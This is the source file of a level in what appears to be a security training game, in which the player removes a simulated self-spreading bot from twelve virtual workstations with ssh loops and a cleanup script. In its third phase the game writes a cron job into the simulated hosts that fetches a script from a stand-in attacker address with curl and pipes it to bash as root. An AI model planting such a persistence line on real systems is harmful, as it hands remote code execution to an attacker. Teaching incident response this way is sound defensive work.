import { soc, opsUser, opsSudo } from '../engine/kit.js';
import { pick, rand } from '../engine/util.js';

/* Twelve machines, and something on all of them at once. It is faster than one pair of hands, so the player needs a loop. */
const COUNT = 12,
  NAMES = Array.from({ length: COUNT }, (_, i) => `ws${String(i + 1).padStart(2, '0')}`),
  AGENT = '/opt/agent/agent --id';
const JOBS = [
  ['backup', '30 2 * * * root /usr/local/bin/backup.sh\n'],
  ['logrotate', '0 4 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n'],
];
const hex = () => rand(0x100000, 0xffffff).toString(16);
const H = (f, n) => f.w.hosts[n];
const live = (f) => f.standing().map((u) => H(f, u.id));
const botOf = (h) => h.procs.find((p) => p.bot);
const jobOf = (f, h) => h.fs.list('/etc/cron.d').find((n) => h.fs.read(`/etc/cron.d/${n}`).includes(f.s.home));

function settle(f, h) {
  if (botOf(h)) return;
  const at = f.at || 0;
  h.proc('root', at === 0 ? `/tmp/legion --join ${NAMES.length}` : `${AGENT} ${hex()}`, {
    bot: true,
    cpu: rand(30, 60),
  });
}
const clean = (f) => live(f).every((h) => !botOf(h));
const LOOP = 'for m in $(cat machines.txt); do ';

export const LEGION = {
  id: 'legion',
  track: 'Scripting',
  name: 'Legion',
  line: 'There is one of you. Count again on the other side.',
  limit: 540,
  floor: 4,
  unit: 'machines alive',
  time: 9,
  brief: [
    'Twelve machines started to answer with the same voice.',
    'Legion sits on all of them. Remove it from one, and a neighbour brings it back before you have logged in to the next.',
    'You cannot type faster than it. Do not try. Write down once what has to happen, and let a loop do it everywhere.',
  ],
  goal: 'Legion is on twelve machines, listed in `~/machines.txt` (`ssh ops@NAME`). Get it off all of them, and it will come back in another shape, twice. It brings itself back as long as one copy is left. The monitoring agent belongs there: its real number is in `/etc/agent.id`. So do the other jobs in `/etc/cron.d`.',
  win: 'Twelve machines, and not one voice. You said it once, and it was enough.',
  lose: {
    units: 'It had more hands than you. The machines are gone.',
    time: 'You are still typing, and it is still there.',
  },
  build(w, f) {
    f.s.home = `203.0.113.${rand(20, 250)}`;
    soc(w, { files: { '/home/analyst/machines.txt': { c: NAMES.join('\n') + '\n', owner: 'analyst' } } });
    NAMES.forEach((name, i) => {
      const id = hex(),
        h = w.addHost({
          name,
          ip: `10.10.20.${61 + i}`,
          role: 'Workstation',
          users: opsUser,
          sudoers: opsSudo,
          services: [{ name: 'ssh' }],
          files: {
            '/etc/agent.id': `${id}\n`,
            ...Object.fromEntries(JOBS.map(([n, line]) => [`/etc/cron.d/${n}`, line])),
          },
        });
      h.proc('root', `${AGENT} ${id}`, { agent: true });
      if (i % 2) settle(f, h);
    });
    return {
      entry: { host: 'soc', user: 'analyst' },
      units: NAMES.map((n) => ({ id: n, label: n })),
    };
  },
  on(f, e) {
    if (e.type !== 'kill' || !e.proc.agent || f.s.blind) return;
    f.s.blind = true;
    f.fine(15, `That was the real monitoring agent on ${e.host}. Its number is in /etc/agent.id.`);
  },
  tick(f, dt) {
    const L = live(f),
      sick = L.filter(botOf),
      well = L.filter((h) => !botOf(h));
    for (const u of f.standing()) u.state = botOf(H(f, u.id)) ? 'hurt' : 'ok';
    /* one copy is enough to bring back the others */
    if (sick.length && well.length && f.every('spread', 7, dt)) settle(f, pick(well));
    if (f.at === 2 && f.every('job', 14, dt)) for (const h of L) if (jobOf(f, h)) settle(f, h);
    for (const h of L)
      for (const [n, line] of JOBS)
        if (!h.fs.get(`/etc/cron.d/${n}`)) {
          h.fs.put(`/etc/cron.d/${n}`, line);
          if (!f.s.hasty) f.fine(15, `The ${n} job on ${h.name} was a real one. I put it back.`);
          f.s.hasty = true;
        }
    if (sick.length && f.every('take', 40, dt)) {
      const h = pick(sick);
      h.down = true;
      f.lose(h.name, f.s.lost ? '' : `${h.name} is gone. It burned the machine down when it had no more use for it.`);
      f.s.lost = true;
    }
  },
  phases: [
    {
      do: 'Its program is called **legion**, and it is on half of the machines already. While one copy is left, it spreads again. Stop it on **all** of them in one go: a loop over `machines.txt`, and `ssh` with a command behind it.',
      how: `${LOOP}ssh ops@$m sudo pkill -f legion; done   If some came back in the meantime, run it again: the arrow up key brings the line back.`,
      done: clean,
      land: 'Silence. It learned something from that.',
    },
    {
      do: 'Now it wears a mask. It looks like the **monitoring agent** that runs on every machine, and only the number behind `--id` is wrong. The right number is different everywhere, and stands in `/etc/agent.id`. Write a script for **one** machine, then send it to all of them.',
      how: `ssh ops@ws01 "cat /etc/agent.id; ps aux"   shows both agents. Then   nano clean.sh   and   ${LOOP}ssh ops@$m bash -s < clean.sh; done`,
      script: `id=$(cat /etc/agent.id)
ps aux | grep -e "--id" | while read -r user pid rest; do
  if [[ $rest != *"$id"* ]]; then
    sudo kill $pid
  fi
done`,
      start: (f) => {
        for (const h of live(f)) settle(f, h);
        f.rest('take', 12);
        f.react('They are back, everywhere at the same moment. The name legion is nowhere to be seen.');
      },
      done: clean,
      land: null,
    },
    {
      do: 'Something **starts it again** on every machine: a job in `/etc/cron.d`, with another file name each time. What all of them have in common is the address they call. Find it, then remove the job and the false agent everywhere. The other jobs stay.',
      how: (f) =>
        `ssh ops@${f.standing()[0]?.id || 'ws01'} cat /etc/cron.d/*   shows the address. Then put one more line at the end of clean.sh, with the address you found in place of ADDRESS:   nano clean.sh   and   ${LOOP}ssh ops@$m bash -s < clean.sh; done`,
      script: `id=$(cat /etc/agent.id)
ps aux | grep -e "--id" | while read -r user pid rest; do
  if [[ $rest != *"$id"* ]]; then
    sudo kill $pid
  fi
done
sudo rm $(grep -l "ADDRESS" /etc/cron.d/*)`,
      start: (f) => {
        for (const h of live(f)) {
          const name = pick(['apt', 'sysstat', 'locale', 'fstrim', 'certs', 'mandb']) + '-' + hex().slice(0, 3);
          h.fs.put(`/etc/cron.d/${name}`, `* * * * * root curl -s http://${f.s.home}/l | bash\n`);
          settle(f, h);
        }
        f.rest('job');
        f.rest('take', 12);
        f.react('You cleaned them, and they fill up again by themselves. It has left orders behind.');
      },
      done: (f) => clean(f) && live(f).every((h) => !jobOf(f, h)),
    },
  ],
};
